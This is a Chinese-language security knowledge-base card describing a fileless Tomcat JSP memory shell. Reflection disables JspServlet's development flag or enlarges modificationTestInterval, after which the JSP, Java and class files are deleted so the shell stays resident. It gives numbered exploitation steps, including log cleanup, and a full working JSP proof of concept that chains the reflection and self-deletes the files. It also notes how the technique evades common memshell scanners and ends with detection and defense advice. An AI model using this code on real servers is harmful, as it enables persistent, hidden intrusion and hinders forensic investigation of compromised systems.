---
id: web-java-component-tomcat-jsp-development-flag-memshell-selfdelete
title: Tomcat JSP 金蝉脱壳内存马：反射关闭 JspServlet development 或调大 modificationTestInterval，删除 JSP/class 文件后仍驻留
type: scenario
domain: web
path: web/java/component/tomcat
technique: tomcat-jsp-development-flag-memshell-selfdelete
tags:
- java
- tomcat
- jasper
- memshell
- jsp
- persistence
- reflection
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V874
  verified_at: '2026-11-16T21:09:14+08:00'
  notes: 已对照原文与全部 7 张图片核对：反射链 request.request→getMappingData().wrapper.instance→JspServlet.options→EmbeddedServletOptions.development=false（图01-02），JspRuntimeContext.jsps 持有 JspServletWrapper/theServlet（图03/07），tomcat-memshell-scanner 只列 servletMappings 中的 JspServlet（图04），HttpJspBase 继承图与 copagent 关键字判定（图05），JspCompilationContext.getClassFileName/getServletJavaFileName 自删除路径（图06）均与卡内一致；modificationTestInterval 默认 4 秒与 isOutDated 逻辑核对无误。原文未给受影响组件版本（Tomcat 7/8/9 结构差异），未设 affected_versions。dedup 最高候选 jsp-wrapper-runtime-context-memshell（0.92）为 addWrapper 自定义子类新增方案，与本卡复用原生 JSP+改 options+自删除不同，force 理由成立；dup-scan 无本卡 pair。未复跑
url: /docs/web/java/component/tomcat/web-java-component-tomcat-jsp-development-flag-memshell-selfdelete/
draft: false
kb_aliases:
- JSP 金蝉脱壳
- JSP 内存马 自删除
- JspServlet development 属性
- modificationTestInterval 内存马
- 删除 class 仍可访问 JSP
- Tomcat JSP 驻留
---

## 一句话结论

在 Tomcat 中，JSP 首次请求后被编译并作为 Servlet 实例保存在 `JspRuntimeContext.jsps` 的 `JspServletWrapper.theServlet` 里；从 JSP 内通过 `request → Request.request → getMappingData().wrapper.instance` 反射拿到 `JspServlet` 的 `EmbeddedServletOptions`，把 `development` 改为 false（或把 `modificationTestInterval` 调得很大），之后即使删除 `.jsp`、生成的 `.java` 与 `.class` 文件，请求该 URI 仍由内存中的 Servlet 实例处理，形成无文件落地的 JSP 内存马；文章同时给出在同一段 JSP 里反射定位并删除自身三份文件的代码。

## 原理

- **JSP 请求的编译判定**：`JspServlet#serviceJspFile` 按 URI 从 `JspRuntimeContext` 取 `JspServletWrapper`；`JspServletWrapper#service` 中 `if (options.getDevelopment() || mustCompile) ctxt.compile()`。首次请求 `mustCompile=true` 触发编译，编译成功后置 false；此后只要 `development=false`，就不会再进入编译分支。
- **编译是否过期由 modificationTestInterval 控制**：`JspCompilationContext.compile()` 先 `jspCompiler.isOutDated()`，其中 `jsw.getLastModificationTest() + modificationTestInterval * 1000 > System.currentTimeMillis()` 时直接返回 false（默认间隔 4 秒）。因此把 `modificationTestInterval` 调成很大的值也能达到同样效果。
- **反射链**：JSP 隐式对象 `request` 的私有字段 `request` 是 `org.apache.catalina.connector.Request`；`getMappingData()` 返回的 `MappingData.wrapper` 是当前 JSP 的 `StandardWrapper`，其私有字段 `instance` 即 `JspServlet`；再取 `JspServlet` 的私有字段 `options`（`EmbeddedServletOptions`），即可修改 `development` 或 `modificationTestInterval`。这与「注册自定义 JspServletWrapper」的内存马不同：本方法不新增类，只改变现有 JSP wrapper 的缓存与编译行为。
- **为什么删文件仍能访问**：编译产物的实例由 `JspServletWrapper.theServlet` 持有（volatile），wrapper 本身常驻 `JspRuntimeContext.jsps`；`wrapper.service` 在跳过编译后直接调用 `servlet.service(request, response)`，完全不读磁盘 JSP。删除 JSP/java/class 只是移除磁盘证据，不影响内存中的实例。
- **自删除链**：同一反射链拿到 `JspServlet.rctxt`（`JspRuntimeContext`）→ `jsps`（`ConcurrentHashMap`）→ 按 `request.getServletPath()` 取当前 `JspServletWrapper` → 其 `ctxt`（`JspCompilationContext`）提供 `getClassFileName()` 与 `getServletJavaFileName()`；JSP 文件路径可由编译类名把下划线还原为点号后 `application.getRealPath` 得到，逐个 `File.delete()`。
- **副作用**：`development` 属于该 context 的 `JspServlet` 全局选项，关闭后已加载 JSP 的修改不会重新编译；但新 JSP 首次请求时 `mustCompile` 仍为 true，会正常编译，不影响其他新页面（文章对此做了验证）。

## 触发条件

- 目标为 Tomcat + Jasper，JSP 可访问且默认以开发模式运行（`development=true`，常见默认）。
- 攻击者已能执行一次 JSP（上传、包含、已有 WebShell）或能以其他方式执行 Java 代码，从而运行反射修改逻辑。
- 无 SecurityManager/模块系统限制 `setAccessible`（Tomcat 7/8/9 常见环境满足）。
- 需要保持 URI 与已编译 JSP 的绑定关系；重启 Tomcat 会丢失内存中的 Servlet，需重新触发。

## 利用步骤

1. 放置一个 JSP WebShell（如 `mem.jsp`）并访问一次，确认其已编译、可执行命令。
2. 在该 JSP 中加入反射代码：`request.getClass().getDeclaredField("request")` → `Request` → `getMappingData()` → `wrapper` → `instance`（JspServlet）→ `options`（EmbeddedServletOptions）→ 将 `development` 设为 false。
3. 再次访问该 JSP 使修改生效；随后删除服务器上的 `mem.jsp`、`mem_jsp.java`、`mem_jsp.class`（手动删除或用卡片中的自删除代码）。
4. 再次请求原 URI，确认命令执行/回显仍正常，即完成无文件驻留；可把 JSP 内容替换成更隐蔽的管理逻辑，并清理访问日志。
5. 若不想改 development，可改为把 `modificationTestInterval` 设为极大值，使 `isOutDated()` 永远返回 false。

## PoC

```jsp
<%
    // 关闭当前 context 的 JspServlet development
    java.lang.reflect.Field requestF = request.getClass().getDeclaredField("request");
    requestF.setAccessible(true);
    org.apache.catalina.connector.Request req =
        (org.apache.catalina.connector.Request) requestF.get(request);
    org.apache.catalina.mapper.MappingData mappingData = req.getMappingData();
    java.lang.reflect.Field wrapperF = mappingData.getClass().getDeclaredField("wrapper");
    wrapperF.setAccessible(true);
    org.apache.catalina.Wrapper wrapper =
        (org.apache.catalina.Wrapper) wrapperF.get(mappingData);
    java.lang.reflect.Field instanceF = wrapper.getClass().getDeclaredField("instance");
    instanceF.setAccessible(true);
    javax.servlet.Servlet jspServlet = (javax.servlet.Servlet) instanceF.get(wrapper);
    java.lang.reflect.Field optionsF = jspServlet.getClass().getDeclaredField("options");
    optionsF.setAccessible(true);
    Object options = optionsF.get(jspServlet);
    java.lang.reflect.Field devF = options.getClass().getDeclaredField("development");
    devF.setAccessible(true);
    devF.set(options, false);   // 或 set modificationTestInterval 为极大值

    // 自删除：jsp/java/class 三份文件
    java.lang.reflect.Field rctxtF = jspServlet.getClass().getDeclaredField("rctxt");
    rctxtF.setAccessible(true);
    org.apache.jasper.JspRuntimeContext rctxt =
        (org.apache.jasper.JspRuntimeContext) rctxtF.get(jspServlet);
    java.lang.reflect.Field jspsF = rctxt.getClass().getDeclaredField("jsps");
    jspsF.setAccessible(true);
    java.util.concurrent.ConcurrentHashMap jsps =
        (java.util.concurrent.ConcurrentHashMap) jspsF.get(rctxt);
    org.apache.jasper.servlet.JspServletWrapper jsw =
        (org.apache.jasper.servlet.JspServletWrapper) jsps.get(request.getServletPath());
    java.lang.reflect.Field ctxtF = jsw.getClass().getDeclaredField("ctxt");
    ctxtF.setAccessible(true);
    org.apache.jasper.JspCompilationContext ctxt =
        (org.apache.jasper.JspCompilationContext) ctxtF.get(jsw);
    new java.io.File(ctxt.getClassFileName()).delete();
    new java.io.File(ctxt.getServletJavaFileName()).delete();
    String jspName = this.getClass().getSimpleName().replaceAll("_", ".");
    new java.io.File(application.getRealPath(jspName)).delete();
%>
```

注意：`MappingData` 包名 Tomcat 7 为 `org.apache.tomcat.util.http.mapper.MappingData`，Tomcat 8/9 为 `org.apache.catalina.mapper.MappingData`。

## 变体与关联

- 注册自定义 `JspServletWrapper` 子类到 `JspRuntimeContext.addWrapper` 的 JSP 型内存马见 [[web-java-component-tomcat-jsp-wrapper-runtime-context-memshell]]；本卡不新增类，只复用已编译的原生 JSP Servlet，类特征更接近正常页面。
- 其他 Tomcat 内存马（Filter/Servlet/Listener/Valve）见 [[web-java-component-tomcat-standardcontext-servlet-memshell]]、[[web-java-component-tomcat-dynamic-filter-memshell]]。
- 查杀侧：`tomcat-memshell-scanner` 遍历 `servletMappings`，而 JSP 的 wrapper 在 `JspRuntimeContext.jsps` 中，因此常规 Servlet 扫描看不到；Copagent 会 dump 所有间接继承 `HttpServlet` 的类（JSP 编译类继承 `HttpJspBase`）并按 `javax.crypto.`、`ProcessBuilder`、`getRuntime`、`shell` 等关键字判定，自定义无关键字马可绕过。排查侧参考 [[defense-detection-tomcat-memshell-scanner-arthas]]，需额外检查 `JspRuntimeContext.jsps` 与磁盘缺失的 JSP 编译类。

## 检测与防御

- 检测：枚举 `JspRuntimeContext.jsps` 中每个 `JspServletWrapper` 的 `jspUri`、`theServlet` 与 `ctxt` 的类/源文件路径，发现磁盘上已不存在对应 JSP/class 但 wrapper 仍在服务；检查 JSP 编译目录中 class 与 java 文件缺失、JSP 文件缺失的孤立 wrapper。
- 检测：对比 `JspServlet` 的 `EmbeddedServletOptions.development` 是否为 false（生产环境可能本就如此，需结合基线）、`modificationTestInterval` 是否被异常放大；监控 `/work` 目录 JSP 编译产物删除事件。
- 防御：JSP 目录与编译目录对 Web 用户不可写；生产环境使用预编译 JSP 并关闭 JSP 运行时编译；限制上传/文件包含到可执行 JSP 的路径；对 JSP 文件与编译产物做完整性巡检。
- 处置：重启 Tomcat 可清除内存实例；删除前先 dump 取证（heap dump/Arthas vmtool）确认恶意 wrapper 与类加载器。
